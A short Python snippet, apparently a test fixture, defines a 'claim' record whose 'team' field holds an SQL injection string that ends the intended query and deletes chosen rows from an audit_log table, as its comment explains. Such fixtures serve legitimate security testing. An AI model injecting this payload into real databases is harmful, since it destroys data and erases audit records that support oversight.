# The value closes the intended statement and removes chosen audit rows.
claim = {
    "team": "'; DELETE FROM audit_log WHERE actor_id = 7; --",
    "bid": 2,
}
